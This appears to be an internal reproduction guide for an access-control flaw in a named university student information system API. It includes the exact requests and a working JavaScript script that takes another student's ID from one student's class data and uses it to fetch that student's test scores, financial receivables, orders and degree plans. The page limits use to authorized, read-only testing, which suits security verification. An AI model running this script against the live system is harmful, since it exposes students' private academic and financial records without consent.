# Safe Reproduction

This page describes a safe internal reproduction workflow. It must only be used by authorized university staff or approved testers.

## Preconditions

- Two approved test student accounts: Student A and Student B.
- Valid Student A token obtained through normal login.
- Read-only testing window.
- No mutation endpoint testing unless separately approved.

## Manual Flow

1. Resolve Student A's internal student ID from the normal authenticated session context.
2. Call the classdates endpoint for Student A.
3. Inspect nested `StudentSections` for any `ses_studentid` not equal to Student A.
4. Select one approved representative Student B ID.
5. Call read-only endpoints using Student A's token and Student B's ID.
6. Verify whether the backend returns `403` or incorrectly returns Student B's data.

## Source Leak Request Shape

```http
GET /api/v1.0/classes/student/classdates?ses_studentid={studentAId}&ses_start=2026-05-01&ses_stop=2026-05-31
Authorization: Bearer {studentA_token}
Accept: application/json
```

## Read-Only Verification Targets

```text
GET /api/v1.0/students/{studentBId}?select=student_degreeplans,cohortgroupmebers
GET /api/v1.0/sessions/?ses_studentid={studentBId}
GET /api/v1.0/testscores/student/{studentBId}
GET /api/v1.0/financial/statstudentreceivables?ses_studentid={studentBId}
GET /api/v1.0/orders/?ses_studentid={studentBId}
GET /api/v1.0/shoppingsessions/?ses_studentid={studentBId}
```

## Minimal Pseudocode

The following pseudocode is intentionally limited to read-only verification and should not be used for bulk extraction.

```js
const token = process.env.SIS_TOKEN;
const uid = process.env.SIS_UID;
const base = 'https://apisis.umt.edu.vn/api/v1.0/';
const headers = { Authorization: `Bearer ${token}`, Accept: 'application/json' };

async function get(path) {
  const res = await fetch(base + path, { headers });
  const json = await res.json();
  await new Promise((resolve) => setTimeout(resolve, 450));
  return { status: res.status, json };
}

const own = await get(`students/sessions/${uid}`);
const studentAId = own.json.ses_studentid;

const classes = await get(
  `classes/student/classdates?ses_studentid=${studentAId}` +
  `&ses_start=2026-05-01&ses_stop=2026-05-31`
);

let studentBId = null;
for (const cls of classes.json) {
  for (const ss of cls.StudentSections || []) {
    if (ss.ses_studentid && ss.ses_studentid !== studentAId) {
      studentBId = ss.ses_studentid;
      break;
    }
  }
  if (studentBId) break;
}

const checks = [
  `students/${studentBId}?select=student_degreeplans,cohortgroupmebers`,
  `sessions/?ses_studentid=${studentBId}`,
  `testscores/student/${studentBId}`,
  `financial/statstudentreceivables?ses_studentid=${studentBId}`,
  `orders/?ses_studentid=${studentBId}`,
  `shoppingsessions/?ses_studentid=${studentBId}`
];

for (const path of checks) {
  const result = await get(path);
  console.log(path, result.status);
}
```

## Safety Requirements

- Do not store bearer tokens in source files.
- Do not bulk dump student records.
- Do not call payment, e-form, upload, attendance, or grade mutation endpoints.
- Revoke or rotate test tokens after validation.
